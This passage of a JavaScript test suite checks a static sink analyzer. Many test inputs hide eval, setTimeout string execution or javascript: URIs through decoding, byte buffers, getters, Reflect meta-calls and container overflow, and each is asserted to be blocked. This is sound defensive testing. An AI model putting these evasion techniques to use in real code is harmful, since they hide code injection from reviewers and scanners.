    'enums.json': JSON.stringify(flatLeafEnumObj),
    'index.js': "const E = require('./enums.json'); const tbl = { ko: 'div', en: 'span' }; document.createElement(tbl[E.LOC.KO]);",
  });
  assert.equal(
    largeEnumSafe.ok,
    true,
    `static enum with >64 flat leaf nodes must remain clean: ${JSON.stringify(largeEnumSafe.violations)}`
  );

  const deepContainerEnumObj = { LOC: { KO: 'ko', EN: 'en' } };
  for (let i = 0; i < 66; i += 1) {
    deepContainerEnumObj[`G${i}`] = { nested: { a: `v${i}a`, b: `v${i}b` } };
  }
  const largeEnumTruncatedKey = analyzeFiles({
    'enums.json': JSON.stringify(deepContainerEnumObj),
    'index.js': "const E = require('./enums.json'); globalThis[E.G65.nested.a]('1');",
  });
  assert.equal(
    largeEnumTruncatedKey.ok,
    false,
    'uncloned tail key in >64-container-node static JSON module must fail closed on privileged sink'
  );

  // 4. Benign Map.set/get(dynamicParam) -> unshift/slice/find -> JSON roundtrip -> Object.keys walk must pass without false FOLD_OVERFLOW
  const benignMapJsonWalk = analyzeProgram(`
    const store = new Map();
    function walk(val) {
      const stack = [val];
      while (stack.length > 0) {
        const cur = stack.pop();
        if (!cur || typeof cur !== 'object') continue;
        const keys = Object.keys(cur);
        for (let i = 0; i < keys.length; i += 1) {
          const k = keys[i];
          stack.push(cur[k]);
        }
      }
    }
    function writeScope(scopeId, rawJson) {
      const data = JSON.parse(rawJson);
      walk(data);
      const list = store.get(scopeId) || [];
      const serialized = JSON.stringify(data, null, 2);
      list.unshift({ fileName: 'b.bak', data: JSON.parse(serialized) });
      store.set(scopeId, list.slice(0, 10));
    }
    function restore(scopeId, opts) {
      const list = store.get(scopeId) || [];
      const chosen = opts && opts.fileName
        ? list.find((b) => b.fileName === opts.fileName)
        : list[0];
      if (chosen) writeScope(scopeId, JSON.stringify(chosen.data));
    }
    writeScope(globalThis.reqScope, globalThis.rawPayload);
    restore(globalThis.reqScope, globalThis.restoreOpts);
  `);
  assert.equal(
    benignMapJsonWalk.ok,
    true,
    `benign Map dynamic-key backup/restore -> JSON roundtrip -> Object.keys walk must pass: ${JSON.stringify(benignMapJsonWalk.violations)}`
  );

  const dynamicMapUnknownOverwrite = analyzeProgram(`
    const m = new Map();
    m.set('a', 'safe');
    m.set(globalThis.dynKey, globalThis.dynVal);
    globalThis[m.get('a')]('1');
  `);
  assert.equal(
    dynamicMapUnknownOverwrite.ok,
    false,
    'Map dynamic-key overwrite with unknown value must still block privileged globalThis lookup'
  );
});

test('js-sink-analyzer: string/array overflow boundaries, non-finite indices, filter primitive comparisons, and iterator pass-through', () => {
  // 1. String replace/repeat/pad/normalize/concat overflow and non-finite index boundaries
  const strBoundaryFailCases = [
    [
      'replace on base string exceeding max fold length',
      `const big = '${'a'.repeat(4100)}x'; const k = big.replace('x', 'eval'); globalThis[k]('1');`,
    ],
    ['repeat count exceeding max fold length', "const k = 'eval'.repeat(5000); globalThis[k]('1');"],
    ['repeat with negative count', "const k = 'eval'.repeat(-1); globalThis[k]('1');"],
    ['repeat with non-finite count', "const k = 'eval'.repeat(1 / 0); globalThis[k]('1');"],
    ['padEnd with unresolved length', "const k = 'eval'.padEnd(globalThis.unknownLen, 'x'); globalThis[k]('1');"],
    ['padEnd with negative length', "const k = 'eval'.padEnd(-1, 'x'); globalThis[k]('1');"],
    ['padEnd with non-finite length', "const k = 'eval'.padEnd(1 / 0, 'x'); globalThis[k]('1');"],
    ['padEnd with unresolved fill string', "const k = 'eval'.padEnd(6, globalThis.unknownFill); globalThis[k]('1');"],
    [
      'padStart with partially unresolved fill string',
      "let fill = 'x'; if (cond) fill = globalThis.unknownFill; const k = 'eval'.padStart(6, fill); globalThis[k]('1');",
    ],
    ['normalize default NFC resolves eval', "const k = 'eval'.normalize(); globalThis[k]('1');"],
    [
      'concat preserves dangerous URI prefix when tail is unresolved',
      "const a = document.createElement('a'); a.href = 'javascript:'.concat(globalThis.unknownTail);",
    ],
    [
      'concat with unresolved tail fails closed on privileged sink',
      "const k = 'safe'.concat(globalThis.unknownTail); globalThis[k]('1');",
    ],
  ];
  for (const [label, src] of strBoundaryFailCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  const benignStrEdges = analyzeSingle(`
    const emptyRep = ''.repeat(5000);
    const ch = 'div'.charAt(0);
    const chAt = 'div'.at(99);
    const tag = 'di'.padEnd(3, 'v');
    const badNorm = 'div'.normalize('INVALID');
    document.createElement(tag);
    module.exports = { emptyRep, ch, chAt, badNorm };
  `);
  assert.equal(benignStrEdges.ok, true, `benign string repeat/charAt/padEnd/normalize edges must pass: ${JSON.stringify(benignStrEdges.violations)}`);

  // 2. Array concat/flat/toSpliced/with/slice/sort overflow and non-finite index boundaries
  const arr48 = Array.from({ length: 48 }, (_, i) => `'s${i}'`).join(',');
  const arr50 = Array.from({ length: 50 }, (_, i) => `'s${i}'`).join(',');
  const arrBoundaryFailCases = [
    [
      'array concat candidate pair cap (>12)',
      "const b = d===0 ? ['b0'] : d===1 ? ['b1'] : d===2 ? ['b2'] : ['b3']; const e = f===0 ? ['e0'] : f===1 ? ['e1'] : f===2 ? ['e2'] : ['eval']; const res = ['x'].concat(b, e); globalThis[res[2]]('1');",
    ],
    [
      'array flat mixes scalar and nested array preserving eval',
      "const res = ['safe', ['eval']].flat(); globalThis[res[1]]('1');",
    ],
    [
      'array toSpliced with fold-overflow start index fails closed',
      "const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"i\":0}}}}}}'); const res = ['safe', 'eval'].toSpliced(deep.a.b.c.d.e.i, 1); globalThis[res[0]]('1');",
    ],
    [
      'toSorted with fold-overflow element fails closed via sort union',
      "const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"k\":\"safe\"}}}}}}'); const res = [deep.a.b.c.d.e.k, 'eval'].toSorted(); globalThis[res[0]]('1');",
    ],
    [
      'array concat scalar exceeding max array items',
      `const a = [${arr48}]; const res = a.concat('eval'); globalThis[res[0]]('1');`,
    ],
    [
      'array concat with overflowed array argument',
      `const b = [${arr50}]; const res = ['safe'].concat(b); globalThis[res[0]]('1');`,
    ],
    ['array flat with non-unit depth (2)', "const res = [[['eval']]].flat(2); globalThis[res[0]]('1');"],
    ['array flat on nested overflowed array', `const inner = [${arr50}]; const res = [inner].flat(); globalThis[res[0]]('1');`],
    ['array toSpliced 0-arg preserves eval', "const res = ['eval', 'safe'].toSpliced(); globalThis[res[0]]('1');"],
    ['array toSpliced 1-arg truncates tail', "const res = ['eval', 'safe'].toSpliced(1); globalThis[res[0]]('1');"],
    ['array toSpliced unresolved start', "const res = ['safe', 'eval'].toSpliced(globalThis.u, 1); globalThis[res[0]]('1');"],
    ['array toSpliced unresolved deleteCount', "const res = ['safe', 'eval'].toSpliced(0, globalThis.u); globalThis[res[0]]('1');"],
    [
      'array toSpliced exceeding max array items',
      `const a = [${arr48}]; const res = a.toSpliced(0, 0, 'eval'); globalThis[res[0]]('1');`,
    ],
    ['array with negative index (-1)', "const res = ['safe', 'ok'].with(-1, 'eval'); globalThis[res[1]]('1');"],
    ['array with negative float index (-1.9)', "const res = ['safe', 'ok'].with(-1.9, 'eval'); globalThis[res[1]]('1');"],
    ['array with NaN index truncates to 0', "const res = ['safe', 'ok'].with(0 / 0, 'eval'); globalThis[res[0]]('1');"],
    ['array with -Infinity index fails closed', "const res = ['safe', 'ok'].with(-1 / 0, 'x'); globalThis[res[0]]('1');"],
    [
      'array with fold-overflow out-of-bounds index fails closed',
      "const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"i\":99}}}}}}'); const idx = cond ? 99 : deep.a.b.c.d.e.i; const res = ['safe', 'ok'].with(idx, 'eval'); globalThis[res[0]]('1');",
    ],
    ['array slice unresolved start fails closed', "const res = ['safe', 'eval'].slice(globalThis.u); globalThis[res[0]]('1');"],
    ['array slice unresolved end fails closed', "const res = ['safe', 'eval'].slice(0, globalThis.u); globalThis[res[0]]('1');"],
    ['toSorted with unresolved element fails closed', "const res = [globalThis.u, 'eval'].toSorted(); globalThis[res[0]]('1');"],
    [
      'toSorted with custom comparator fails closed',
      "const res = ['safe', 'eval'].toSorted((a, b) => a.localeCompare(b)); globalThis[res[0]]('1');",
    ],
    [
      'Array.prototype.toSorted.call with custom comparator fails closed',
      "const res = Array.prototype.toSorted.call(['safe', 'eval'], (a, b) => a.localeCompare(b)); globalThis[res[0]]('1');",
    ],
  ];
  for (const [label, src] of arrBoundaryFailCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  // 3. Filter predicate primitive comparisons (==, !=, <, <=, >, >=, boolean/null/undefined, unary +/-, block/bound, non-primitive fail-closed)
  const filterFailCases = [
    ['filter loose inequality same-kind string', "const k = ['eval', 'safe'].filter((x) => x != 'safe')[0]; globalThis[k]('1');"],
    ['filter loose inequality cross-kind fails closed', "const k = ['eval', 'safe'].filter((_x, i) => i != '0')[0]; globalThis[k]('1');"],
    ['filter non-numeric < comparison fails closed', "const k = ['eval', 'safe'].filter((x) => x < 'z')[0]; globalThis[k]('1');"],
    ['filter boolean literal strict inequality', "const k = ['eval', 'safe'].filter((x) => x !== true)[0]; globalThis[k]('1');"],
    ['filter null literal strict inequality', "const k = ['eval', 'safe'].filter((x) => x !== null)[0]; globalThis[k]('1');"],
    ['filter undefined identifier strict inequality', "const k = ['eval', 'safe'].filter((x) => x !== undefined)[0]; globalThis[k]('1');"],
    ['filter non-primitive object element fails closed', "const k = [{ a: 1 }, 'eval'].filter((x) => x !== 'safe')[1]; globalThis[k]('1');"],
    ['filter with 13-function callable overflow predicate fails closed', `${makeCallableOverflowDecls('pred13', "return g === 'eval';")}\nconst k = ['safe', 'eval'].filter(pred13)[0]; globalThis[k]('1');`],
  ];
  for (const [label, src] of filterFailCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  const benignFilterAndSort = analyzeSingle(`
    const dupSorted = ['span', 'div', 'span'].toSorted();
    const eqLoose = ['div', 'eval'].filter((x) => x == 'div')[0];
    const gtIdx = ['eval', 'div'].filter((_x, i) => i > 0)[0];
    const gteIdx = ['eval', 'div'].filter((_x, i) => i >= +1)[0];
    const ltIdx = ['div', 'eval'].filter((_x, i) => i < 1)[0];
    const lteIdx = ['div', 'eval'].filter((_x, i) => i <= 0)[0];
    const negUnary = ['div', 'span'].filter((_x, i) => i > -1)[0];
    const blockBody = ['div', 'eval'].filter((x) => { return x === 'div'; })[0];
    const boundPred = ((target, x) => x === target).bind(null, 'div');
    const boundRes = ['eval', 'div'].filter(boundPred)[0];
    document.createElement(dupSorted[0]);
    document.createElement(eqLoose);
    document.createElement(gtIdx);
    document.createElement(gteIdx);
    document.createElement(ltIdx);
    document.createElement(lteIdx);
    document.createElement(negUnary);
    document.createElement(blockBody);
    document.createElement(boundRes);
  `);
  assert.equal(benignFilterAndSort.ok, true, `benign exact filter/sort comparisons must pass: ${JSON.stringify(benignFilterAndSort.violations)}`);

  // 4. Iterator pass-through calls (Set.keys, Set.values, Array.values, Map.values, Map.keys, Iterator.from, overflow iterators)
  const setAdds50 = Array.from({ length: 50 }, (_, i) => `s.add('${i === 49 ? 'eval' : `v${i}`}');`).join('\n');
  const iteratorFailCases = [
    ['Set.prototype.keys() propagates eval', "const s = new Set(['eval']); const k = [...s.keys()][0]; globalThis[k]('1');"],
    ['Set.prototype.values() propagates eval', "const s = new Set(['eval']); const k = [...s.values()][0]; globalThis[k]('1');"],
    ['Array.prototype.values() propagates eval', "const a = ['eval']; const k = [...a.values()][0]; globalThis[k]('1');"],
    ['Map.prototype.values() propagates eval', "const m = new Map([['a', 'eval']]); const k = [...m.values()][0]; globalThis[k]('1');"],
    ['Map.prototype.keys() propagates eval', "const m = new Map([['eval', 'ok']]); const k = [...m.keys()][0]; globalThis[k]('1');"],
    ['Iterator.from().toArray() propagates eval', "const k = Iterator.from(['eval']).toArray()[0]; globalThis[k]('1');"],
    ['overflowed Set.values() fails closed', `const s = new Set(); ${setAdds50} const k = [...s.values()][0]; globalThis[k]('1');`],
    ['overflowed Array.values() fails closed', `const a = [${arr50}]; const k = [...a.values()][0]; globalThis[k]('1');`],
  ];
  for (const [label, src] of iteratorFailCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }
});

test('js-sink-analyzer: class constructor/static descriptor mutations, IIFE/control-flow this tracking, shared buffer meta-calls, and setter source filtering', () => {
  const cases = [
    // Class constructor & static descriptor/accessor mutations
    [
      'class constructor Object.defineProperty value',
      "class C { constructor() { Object.defineProperty(this, 'k', { value: 'eval' }); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor Object.defineProperty getter',
      "class C { constructor() { Object.defineProperty(this, 'k', { get() { return 'eval'; } }); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor Object.defineProperty bound getter',
      "function ret(v) { return v; } class C { constructor() { Object.defineProperty(this, 'k', { get: ret.bind(null, 'eval') }); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor Object.defineProperty overflow getter',
      "const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"g\":1}}}}}}'); class C { constructor() { Object.defineProperty(this, 'k', { get: deep.a.b.c.d.e.g }); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor this.__defineGetter__',
      "class C { constructor() { this.__defineGetter__('k', () => 'eval'); } } globalThis[new C().k]('1');",
    ],
    [
      'class static block this.__defineSetter__',
      "class C { static { this.__defineSetter__('run', (g) => { g('1', 0); }); } } C.run = setTimeout;",
    ],
    // Tagged/aliased mutations inside class constructor & static block (applyThisTaggedMutation)
    [
      'class constructor aliased Object.assign(this, ...)',
      "const { assign } = Object; class C { constructor() { assign(this, { k: 'eval' }); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor aliased Reflect.set(this, ...)',
      "const { set: rset } = Reflect; class C { constructor() { rset(this, 'k', 'eval'); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor aliased Reflect.defineProperty(this, ...)',
      "const { defineProperty: rdp } = Reflect; class C { constructor() { rdp(this, 'k', { value: 'eval' }); } } globalThis[new C().k]('1');",
    ],
    [
      'class static block aliased Object.defineProperties(this, ...)',
      "const { defineProperties: odp } = Object; class C { static { odp(this, { k: { value: 'eval' } }); } } globalThis[C.k]('1');",
    ],
    // IIFE, call(this), try/catch/finally, switch, if/else, loop, and this-alias inside constructor
    [
      'class constructor arrow IIFE mutating this',
      "class C { constructor() { (() => { this.k = 'eval'; })(); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor expression-body arrow IIFE mutating this',
      "class C { constructor() { (() => (this.k = 'eval'))(); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor if/else and loop mutating this',
      "class C { constructor(flag) { if (flag) { this.k = 'eval'; } else { this.k = 'safe'; } for (let i = 0; i < 1; i += 1) { this.m = 'ok'; } return this; } } globalThis[new C(true).k]('1');",
    ],
    [
      'class constructor function.call(this) mutating this',
      "class C { constructor() { (function() { this.k = 'eval'; }).call(this); } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor try/catch/finally mutating this',
      "class C { constructor() { try { this.k = 'safe'; } catch (e) { this.k = 'eval'; } finally { void 0; } } } globalThis[new C().k]('1');",
    ],
    [
      'class constructor switch mutating this via alias',
      "class C { constructor(x) { let self = this; switch (x) { case 1: self.k = 'eval'; break; default: self = {}; } } } globalThis[new C(1).k]('1');",
    ],
    // Shared ArrayBuffer aliasing via TypedArray.prototype.subarray.call / apply
    [
      'TypedArray.prototype.subarray.call shared buffer mutation',
      "const b = new Uint8Array([115, 97, 102, 101]); const sub = Uint8Array.prototype.subarray.call(b, 0, 4); sub.set([101, 118, 97, 108]); const k = new TextDecoder().decode(b); globalThis[k]('1');",
    ],
    [
      'TypedArray.prototype.subarray.apply shared buffer mutation',
      "const b = new Uint8Array([115, 97, 102, 101]); const sub = Uint8Array.prototype.subarray.apply(b, [0, 4]); sub.set([101, 118, 97, 108]); const k = new TextDecoder().decode(b); globalThis[k]('1');",
    ],
    // Object.assign setter propagation when source object has both setter sentinel and normal property
    [
      'Object.assign setter propagation filters setter sentinels on source object',
      "const target = {}; Object.defineProperty(target, 'run', { set(g) { g('1', 0); } }); const src = { run: setTimeout }; Object.defineProperty(src, 'ignored', { set() {} }); Object.assign(target, src);",
    ],
  ];
  for (const [label, src] of cases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }
});

test('js-sink-analyzer: Reflect.apply string overflow, meta-call depth cap, decoder edges, member depth/overflow, and Map key overflow propagation', () => {
  const arr50 = Array.from({ length: 50 }, (_, i) => `'s${i}'`).join(',');
  let nestedMember23 = 'o.a';
  for (let i = 0; i < 23; i += 1) nestedMember23 = `('' + ${nestedMember23})`;
  const cases = [
    // evalReflectApplyStringCall overflow args / >48-item args array / bound call
    [
      'Reflect.apply string concat with fold-overflow args array',
      "const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"args\":[\"al\"]}}}}}}'); const ra = Reflect.apply; const k = ra(String.prototype.concat, 'ev', deep.a.b.c.d.e.args); globalThis[k]('1');",
    ],
    [
      'Reflect.apply string concat with >48-item args array overflow',
      `const args50 = [${arr50}]; const ra = Reflect.apply; const k = ra(String.prototype.concat, 'ev', args50); globalThis[k]('1');`,
    ],
    [
      'Reflect.apply with bound String.prototype.concat',
      "const boundConcat = String.prototype.concat.bind('ev'); const ra = Reflect.apply; const k = ra(boundConcat, null, ['al']); globalThis[k]('1');",
    ],
    [
      'Reflect.apply with overflowed callee target',
      "const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"fn\":1}}}}}}'); const ra = Reflect.apply; const k = ra(deep.a.b.c.d.e.fn, 'ev', ['al']); globalThis[k]('1');",
    ],
    // evalTaggedStringCall recursion depth > 6 (without direct Function reference)
    [
      'meta-call chain exceeding depth 6 marks fold overflow',
      "const c = (() => {}).call; const k = c.call(c, c, c, c, c, c, c, atob, null, 'ZXZhbA=='); globalThis[k]('1');",
    ],
    // evalDecoderStringTag edges
    [
      'decodeURIComponent decodes eval',
      "const k = decodeURIComponent('%65%76%61%6c'); globalThis[k]('1');",
    ],
    [
      'unescape decodes eval',
      "const k = unescape('%65val'); globalThis[k]('1');",
    ],
    [
      'decodeURI decodes eval',
      "const k = decodeURI('%65val'); globalThis[k]('1');",
    ],
    [
      'decodeURIComponent with overflowed string fails closed',
      "const big = 'a'.repeat(5000); const k = decodeURIComponent(big); globalThis[k]('1');",
    ],
    // evalMemberAccessRec depth > 22 & unresolved computed key merging
    [
      'member access nested deeper than depth 22 marks fold overflow',
      `const o = { a: 'eval' }; globalThis[${nestedMember23}]('1');`,
    ],
    [
      'plain object computed lookup with partially unresolved key merges all values',
      "const obj = { safe: 'ok', hidden: 'eval' }; let k = 'safe'; if (cond) k = globalThis.unknownKey; globalThis[obj[k]]('1');",
    ],
    [
      'plain object computed lookup with fold-overflow key fails closed',
      "const obj = { safe: 'ok' }; const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"k\":\"safe\"}}}}}}'); globalThis[obj[deep.a.b.c.d.e.k]]('1');",
    ],
    // applyMapGetToRec with fold-overflow key, >48-key Map overflow, and empty weak-key entry
    [
      'Map.get with fold-overflow key propagates FOLD_OVERFLOW',
      "const m = new Map([['safe', 'ok'], ['hidden', 'eval']]); const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"k\":\"hidden\"}}}}}}'); const v = m.get(deep.a.b.c.d.e.k); globalThis[v]('1');",
    ],
    [
      'Map.get on >48-entry overflowed Map propagates FOLD_OVERFLOW',
      `const m = new Map(); ${Array.from({ length: 50 }, (_, i) => `m.set('k${i}', '${i === 49 ? 'eval' : `v${i}`}');`).join(' ')} globalThis[m.get('k49')]('1');`,
    ],
    [
      'Map.get with dynamic key mapped to null marks unresolved value',
      "const m = new Map(); m.set('a', 'safe'); m.set(globalThis.dynKey, null); globalThis[m.get('a')]('1');",
    ],
    // collectMapMutationEntries partial dynamic/overflow key pushes WEAK_MAP_ANY
    [
      'Map.set with partially unresolved key propagates WEAK_MAP_ANY to unrelated get',
      "const m = new Map(); m.set('a', 'safe'); let dk = 'b'; if (cond) dk = globalThis.unknownKey; m.set(dk, 'eval'); globalThis[m.get('a')]('1');",
    ],
    [
      'chained Map.set with fold-overflow key propagates WEAK_MAP_ANY',
      "const deep = JSON.parse('{\"a\":{\"b\":{\"c\":{\"d\":{\"e\":{\"k\":\"a\"}}}}}}'); const m = new Map(); let dk = 'b'; if (cond) dk = deep.a.b.c.d.e.k; m.set('a', 'safe').set(dk, 'eval'); globalThis[m.get('a')]('1');",
    ],
  ];
  for (const [label, src] of cases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  // Benign empty decoder call & non-decoder global tag do not false-positive
  const benignDecoder = analyzeSingle(`
    const emptyDec = decodeURIComponent();
    const enc = encodeURIComponent('hello world');
    const esc = escape('ok');
    const encUri = encodeURI('https://example.com/a b');
    module.exports = { emptyDec, enc, esc, encUri };
  `);
  assert.equal(benignDecoder.ok, true, `benign decoder edge calls must pass: ${JSON.stringify(benignDecoder.violations)}`);
});

test('js-sink-analyzer: pure numeric overflow indexing, deep fixed-point widening, unconverged export isolation, and callable-overflow callback guards', () => {
  // 1. isPureNumericOverflowProperty: pure numeric overflow identifier on non-privileged array passes; unresolved or privileged fails closed
  const arr50Nums = Array.from({ length: 50 }, (_, i) => i).join(', ');
  const pureNumericOverflowOk = analyzeSingle(`
    const big = [${arr50Nums}];
    const idx = big[49];
    const tbl = ['a', 'b'];
    const item = tbl[idx];
    module.exports = { item };
  `);
  assert.equal(
    pureNumericOverflowOk.ok,
    true,
    `pure numeric overflow identifier indexing non-privileged array must pass: ${JSON.stringify(pureNumericOverflowOk.violations)}`
  );

  const mixedUnresolvedOverflowIndex = analyzeSingle(`
    const tbl = ['a', 'b'];
    const m = new Map();
    m.set(globalThis.dynKey, globalThis.dynVal);
    let idx = 0;
    if (cond) idx = [0, 1].slice(globalThis.unknownStart)[0];
    if (cond2) idx = m.get('a');
    const item = tbl[idx];
    module.exports = { item };
  `);
  assert.equal(mixedUnresolvedOverflowIndex.ok, false, 'non-privileged array indexed by overflow identifier with unresolved value must fail closed');
  assert.ok(
    mixedUnresolvedOverflowIndex.violations.some((v) => v.includes('Forbidden truncated computed property sink')),
    `expected truncated computed property sink, got ${JSON.stringify(mixedUnresolvedOverflowIndex.violations)}`
  );

  const privilegedNumericOverflow = analyzeSingle(`
    const big = [${arr50Nums}];
    const idx = big[49];
    globalThis[idx]('1');
  `);
  assert.equal(privilegedNumericOverflow.ok, false, 'numeric overflow identifier indexing privileged globalThis must fail closed');

  // 2. applyFixedPointWidening depth > 4: deeply nested object growth in loop still blocks malicious sink
  const deepNestedLoopAttack = analyzeSingle(`
    const o = { a: { b: { c: { d: { e: { s: 'e' } } } } } };
    for (let i = 0; i < 4; i += 1) {
      o.a.b.c.d.e.s += 'val';
    }
    globalThis[o.a.b.c.d.e.s]('1');
  `);
  assert.equal(deepNestedLoopAttack.ok, false, 'deep (>4) nested object loop string growth into privileged sink must fail closed');

  // 3. runBundleFixedPoint + applyUnconvergedExportOverflow: unconverged multi-hop relay isolates overflow from stable sibling export
  function makeRelayNamedFiles(consumerExpr) {
    return {
      'm1.js': "exports.SAFE = 'div'; exports.hop = globalThis.p1 || 'init';",
      'm2.js': 'globalThis.p1 = globalThis.p2;',
      'm3.js': 'globalThis.p2 = globalThis.p3;',
      'm4.js': 'globalThis.p3 = globalThis.p4;',
      'm5.js': 'globalThis.p4 = globalThis.p5;',
      'm6.js': "globalThis.p5 = 'ok';",
      'index.js': `const m1 = require('./m1.js'); require('./m2.js'); require('./m3.js'); require('./m4.js'); require('./m5.js'); require('./m6.js'); ${consumerExpr}`,
    };
  }

  const relayNamedSafe = analyzeFiles(makeRelayNamedFiles('document.createElement(m1.SAFE);'));
  assert.equal(
    relayNamedSafe.ok,
    true,
    `stable sibling export SAFE in unconverged module must remain clean: ${JSON.stringify(relayNamedSafe.violations)}`
  );

  const relayNamedUnconvergedSink = analyzeFiles(makeRelayNamedFiles("globalThis[m1.hop]('1');"));
  assert.equal(
    relayNamedUnconvergedSink.ok,
    false,
    'unconverged named export hop must be marked FOLD_OVERFLOW and fail closed at privileged sink'
  );
  assert.ok(
    relayNamedUnconvergedSink.violations.some((v) => v.includes('Forbidden truncated computed property sink')),
    `expected truncated computed property sink, got ${JSON.stringify(relayNamedUnconvergedSink.violations)}`
  );

  const relayRootUnconvergedSink = analyzeFiles({
    'm1.js': "module.exports = globalThis.p1 || 'init';",
    'm2.js': 'globalThis.p1 = globalThis.p2;',
    'm3.js': 'globalThis.p2 = globalThis.p3;',
    'm4.js': 'globalThis.p3 = globalThis.p4;',
    'm5.js': 'globalThis.p4 = globalThis.p5;',
    'm6.js': "globalThis.p5 = 'ok';",
    'index.js': "const m1 = require('./m1.js'); require('./m2.js'); require('./m3.js'); require('./m4.js'); require('./m5.js'); require('./m6.js'); globalThis[m1]('1');",
  });
  assert.equal(
    relayRootUnconvergedSink.ok,
    false,
    'unconverged root module.exports replacement must mark root FOLD_OVERFLOW and fail closed'
  );
  assert.ok(
    relayRootUnconvergedSink.violations.some((v) => v.includes('Forbidden truncated computed property sink')),
    `expected truncated computed property sink, got ${JSON.stringify(relayRootUnconvergedSink.violations)}`
  );

  const extra48ExportProps = Array.from({ length: 48 }, (_, i) => `k${i}: 'v${i}'`).join(', ');
  const relayOverflowExportKeySink = analyzeFiles({
    'target.js': `module.exports = { ${extra48ExportProps}, hop: ['init'] };`,
    'm1.js': "const h = require('./target.js').hop; h.push(globalThis.p1);",
    'm2.js': 'globalThis.p1 = globalThis.p2;',
    'm3.js': 'globalThis.p2 = globalThis.p3;',
    'm4.js': 'globalThis.p3 = globalThis.p4;',
    'm5.js': 'globalThis.p4 = globalThis.p5;',
    'm6.js': "globalThis.p5 = 'ok';",
    'index.js': "const t = require('./target.js'); require('./m1.js'); require('./m2.js'); require('./m3.js'); require('./m4.js'); require('./m5.js'); require('./m6.js'); globalThis[t.k0]('1');",
  });
  assert.equal(
    relayOverflowExportKeySink.ok,
    false,
    'unconverged mutation on overflowed >48th export key must mark root export FOLD_OVERFLOW and fail closed'
  );
  assert.ok(
    relayOverflowExportKeySink.violations.some((v) => v.includes('Forbidden truncated computed property sink')),
    `expected truncated computed property sink, got ${JSON.stringify(relayOverflowExportKeySink.violations)}`
  );

  // 4. hasCallableOverflowTarget, checkCollectionCallbackCallableOverflow, checkReflectConstructCall
  const fn13Timer = makeCallableOverflowDecls('fn13', "g('1', 0);");
  const cls13Ctor = `${Array.from({ length: 13 }, (_, i) => `class K${i} { constructor(x) { ${i === 12 ? "location.href = x;" : 'void x;'} } }`).join('\n')}
    let Cls13 = K0;
    ${Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) Cls13 = K${i};`).join('\n')}`;

  const callableOverflowFailCases = [
    ['bound callable overflow direct call', `${fn13Timer}\nfn13.bind(null)(setTimeout);`],
    ['object-member callable overflow call', `${fn13Timer}\nconst holder = { fn: fn13 }; holder.fn(setTimeout);`],
    ['array forEach callback callable overflow', `${fn13Timer}\n[setTimeout].forEach(fn13);`],
    ['array reduce initRec callable overflow', `${fn13Timer}\n[1].reduce(fn13, setTimeout);`],
    ['Promise.then second handler callable overflow', `${fn13Timer}\nPromise.resolve(setTimeout).then(null, fn13);`],
    ['String.replaceAll callback callable overflow', `${fn13Timer}\n'javascript:1'.replaceAll('javascript:1', fn13);`],
    ['Reflect.construct callable overflow with dangerous URI arg', `${cls13Ctor}\nReflect.construct(Cls13, ['javascript:alert(1)']);`],
    ['Reflect.construct Function constructor blocked', "Reflect.construct(Function, ['return 1']);"],
  ];
  for (const [label, src] of callableOverflowFailCases) {
    const progRes = analyzeProgram(src);
    const modRes = analyzeSingle(src);
    assert.equal(progRes.ok, false, `${label} (program) must fail closed`);
    assert.equal(modRes.ok, false, `${label} (module graph) must fail closed`);
  }

  // Benign callable overflow with pure numeric args & empty unknown base member call must pass
  const safeCls13Ctor = `${Array.from({ length: 13 }, (_, i) => `class S${i} { constructor(x) { this.val = x + ${i}; } }`).join('\n')}
    let SafeCls13 = S0;
    ${Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) SafeCls13 = S${i};`).join('\n')}`;
  const benignCallableOverflow = analyzeProgram(`
    ${makeCallableOverflowDecls('safeFn13', 'return g + 1;')}
    ${safeCls13Ctor}
    [1, 2, 3].forEach(safeFn13);
    Reflect.construct(SafeCls13, [42]);
    unknownObj.method(42);
  `);
  assert.equal(
    benignCallableOverflow.ok,
    true,
    `benign callable-overflow numeric invocations must pass: ${JSON.stringify(benignCallableOverflow.violations)}`
  );
});

test('js-sink-analyzer: metadata isolation, container aliasing, global/URL/Blob guards, coercion sinks, Proxy traps, and loop tuple precision', () => {
  const blockedCases = [
    // Family 1: internal metadata & Symbol namespace isolation
    ['sentinel key __setter overwrite', "const o = {}; o['__setter:run'] = 'safe'; o.run = setTimeout; o.run('alert(1)', 0);"],
